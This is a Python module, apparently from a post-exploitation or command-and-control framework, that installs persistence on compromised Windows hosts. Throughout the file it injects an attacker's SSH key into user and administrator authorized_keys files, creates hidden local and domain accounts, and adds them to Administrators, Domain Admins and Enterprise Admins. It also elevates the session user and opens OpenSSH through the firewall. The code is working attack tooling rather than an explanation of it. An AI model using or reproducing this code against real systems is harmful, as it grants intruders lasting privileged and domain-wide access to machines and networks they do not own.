"""
Bind Persistence: SSH key injection and admin user creation.

1. Add SSH authorized_key to target user's .ssh directory
2. Create a new local admin user
3. Optionally enable OpenSSH service
"""

from .base import BaseOperation, extract_download_data, execute_long, get_target_obj


async def run_persistence(op_id: str, session_id: str, params: dict):
    """Dispatch to the correct persistence sub-operation based on action ID."""
    action_id = params.get("_action_id", "")
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=action_id)
    session = await op.get_session()

    if action_id.endswith("-ssh"):
        # win-persist-ssh / linux-persist-ssh
        ssh_pubkey = params.get("ssh_public_key", "").strip()
        if ssh_pubkey:
            op.log("Adding SSH public key...")
            await add_ssh_key(session, op, ssh_pubkey)
        else:
            op.log("No SSH public key provided", level="error")

    elif action_id.endswith("-domain-admin"):
        # win-persist-domain-admin (must be checked before -admin)
        username = params.get("admin_username", "svcadmin")
        password = params.get("admin_password", "")
        if password:
            op.log(f"Creating domain user: {username}")
            await create_domain_admin(session, op, username, password)
        else:
            op.log("No password provided for domain user", level="error")

    elif action_id.endswith("-admin"):
        # win-persist-admin
        username = params.get("admin_username", "svcadmin")
        password = params.get("admin_password", "")
        if password:
            op.log(f"Creating admin user: {username} / {password}")
            await create_admin_user(session, op, username, password)
        else:
            op.log("No password provided for admin user", level="error")

    elif action_id.endswith("-elevate"):
        # win-persist-elevate
        username = getattr(get_target_obj(session), "Username", "")
        if not username:
            op.log("Could not determine session username", level="error")
            return
        op.log(f"Elevating session user: {username}")
        await elevate_session_user(session, op, username)

    elif action_id.endswith("-openssh"):
        # win-persist-openssh
        op.log("Enabling OpenSSH service...")
        await enable_openssh(session, op)

    else:
        op.log(f"Unknown persistence action: {action_id}", level="error")
        return

    op.log("Persistence operation completed")


async def add_ssh_key(session, op, pubkey: str):
    """Add SSH public key to the current user's authorized_keys."""
    try:
        # Get user profile path
        op.log_cmd("execute", "cmd.exe", ["/c", "echo", "%USERPROFILE%"])
        result = await session.execute("cmd.exe", ["/c", "echo", "%USERPROFILE%"], output=True)
        profile = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""
        if not profile:
            op.log("Could not determine USERPROFILE", level="error")
            return

        ssh_dir = f"{profile}\\.ssh"
        auth_keys = f"{ssh_dir}\\authorized_keys"

        # Create .ssh directory
        op.log_cmd("mkdir", ssh_dir)
        await session.mkdir(ssh_dir)

        # Try to download existing authorized_keys
        existing_content = b""
        try:
            op.log_cmd("download", auth_keys)
            dl = await session.download(auth_keys)
            existing_content = extract_download_data(dl)
        except Exception:
            pass  # File doesn't exist yet

        # Append the new key
        new_content = existing_content
        if not new_content.endswith(b"\n"):
            new_content += b"\n"
        new_content += pubkey.encode() + b"\n"

        op.log_cmd("upload", "authorized_keys", dest=auth_keys)
        await session.upload(auth_keys, new_content)
        op.log(f"SSH key added to {auth_keys}")

        # Also handle ProgramData admin keys if we're admin
        admin_keys = r"C:\ProgramData\ssh\administrators_authorized_keys"
        try:
            existing_admin = b""
            try:
                op.log_cmd("download", admin_keys)
                dl = await session.download(admin_keys)
                existing_admin = extract_download_data(dl)
            except Exception:
                pass

            admin_content = existing_admin
            if not admin_content.endswith(b"\n"):
                admin_content += b"\n"
            admin_content += pubkey.encode() + b"\n"

            op.log_cmd("upload", "administrators_authorized_keys", dest=admin_keys)
            await session.upload(admin_keys, admin_content)
            op.log(f"SSH key also added to {admin_keys}")
        except Exception:
            op.log("Could not write to administrators_authorized_keys (may not be admin)", level="debug")

    except Exception as e:
        op.log(f"SSH key injection failed: {e}", level="error")


async def create_admin_user(session, op, username: str, password: str):
    """Create a local user and add to Administrators group."""
    try:
        # Create user
        net_add_args = ["user", username, password, "/add"]
        op.log_cmd("execute", "net.exe", net_add_args)
        result = await session.execute("net.exe", net_add_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net user add: {stdout.strip()} {stderr.strip()}")

        # Add to Administrators
        net_group_args = ["localgroup", "Administrators", username, "/add"]
        op.log_cmd("execute", "net.exe", net_group_args)
        result = await session.execute("net.exe", net_group_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net localgroup add: {stdout.strip()} {stderr.strip()}")

        # Add to Remote Desktop Users
        rdp_group_args = ["localgroup", "Remote Desktop Users", username, "/add"]
        op.log_cmd("execute", "net.exe", rdp_group_args)
        result = await session.execute("net.exe", rdp_group_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net localgroup RDP add: {stdout.strip()} {stderr.strip()}")

        # Add to Remote Management Users
        winrm_group_args = ["localgroup", "Remote Management Users", username, "/add"]
        op.log_cmd("execute", "net.exe", winrm_group_args)
        result = await session.execute("net.exe", winrm_group_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net localgroup WinRM add: {stdout.strip()} {stderr.strip()}")

        op.log(f"Admin user {username} created and added to Administrators, Remote Desktop Users, Remote Management Users")

    except Exception as e:
        op.log(f"Admin user creation failed: {e}", level="error")


async def create_domain_admin(session, op, username: str, password: str):
    """Create a domain user and add to Domain Admins, Enterprise Admins, and local Administrators."""
    try:
        # Create domain user
        net_add_args = ["user", username, password, "/add", "/Y", "/domain"]
        op.log_cmd("execute", "net.exe", net_add_args)
        result = await session.execute("net.exe", net_add_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net user add /domain: {stdout.strip()} {stderr.strip()}")

        # Add to local Administrators
        admin_args = ["localgroup", "Administrators", username, "/add", "/Y", "/domain"]
        op.log_cmd("execute", "net.exe", admin_args)
        result = await session.execute("net.exe", admin_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net localgroup Administrators: {stdout.strip()} {stderr.strip()}")

        # Add to Domain Admins
        da_args = ["group", "Domain Admins", username, "/add", "/domain"]
        op.log_cmd("execute", "net.exe", da_args)
        result = await session.execute("net.exe", da_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net group Domain Admins: {stdout.strip()} {stderr.strip()}")

        # Add to Enterprise Admins
        ea_args = ["group", "Enterprise Admins", username, "/add", "/domain"]
        op.log_cmd("execute", "net.exe", ea_args)
        result = await session.execute("net.exe", ea_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        op.log(f"net group Enterprise Admins: {stdout.strip()} {stderr.strip()}")

        # Verify the user
        verify_args = ["user", username, "/domain"]
        op.log_cmd("execute", "net.exe", verify_args)
        result = await session.execute("net.exe", verify_args, output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"net user /domain verify:\n{stdout.strip()}")

        op.log(f"Domain admin {username} created and added to Administrators, Domain Admins, Enterprise Admins")

    except Exception as e:
        op.log(f"Domain admin creation failed: {e}", level="error")


async def elevate_session_user(session, op, username: str):
    """Add the current session user to Administrators, Remote Desktop Users, and Remote Management Users."""
    groups = ["Administrators", "Remote Desktop Users", "Remote Management Users"]
    try:
        for group in groups:
            group_args = ["localgroup", group, username, "/add"]
            op.log_cmd("execute", "net.exe", group_args)
            result = await session.execute("net.exe", group_args, output=True)
            stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
            stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
            op.log(f"net localgroup {group}: {stdout.strip()} {stderr.strip()}")

        op.log(f"User {username} added to Administrators, Remote Desktop Users, Remote Management Users")

    except Exception as e:
        op.log(f"Elevate session user failed: {e}", level="error")


async def enable_openssh(session, op):
    """Enable and start the OpenSSH server service."""
    try:
        # Install OpenSSH Server capability
        ps_install_args = [
            "-ExecutionPolicy", "Bypass", "-Command",
            "Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0",
        ]
        op.log_cmd("execute", "powershell.exe", ps_install_args)
        result = await execute_long(session, "powershell.exe", ps_install_args, timeout=300)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        op.log(f"OpenSSH install: {stdout.strip()}")

        # Start sshd service
        ps_start_args = ["-Command", "Start-Service sshd"]
        op.log_cmd("execute", "powershell.exe", ps_start_args)
        await execute_long(session, "powershell.exe", ps_start_args, timeout=60)

        # Set sshd to auto start
        ps_auto_args = ["-Command", "Set-Service -Name sshd -StartupType Automatic"]
        op.log_cmd("execute", "powershell.exe", ps_auto_args)
        await execute_long(session, "powershell.exe", ps_auto_args, timeout=60)

        # Configure firewall
        ps_fw_args = [
            "-Command",
            "New-NetFirewallRule -Name sshd -DisplayName 'OpenSSH Server' "
            "-Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22",
        ]
        op.log_cmd("execute", "powershell.exe", ps_fw_args)
        await execute_long(session, "powershell.exe", ps_fw_args, timeout=60)

        op.log("OpenSSH server enabled and started on port 22")

    except Exception as e:
        op.log(f"OpenSSH enable failed: {e}", level="error")
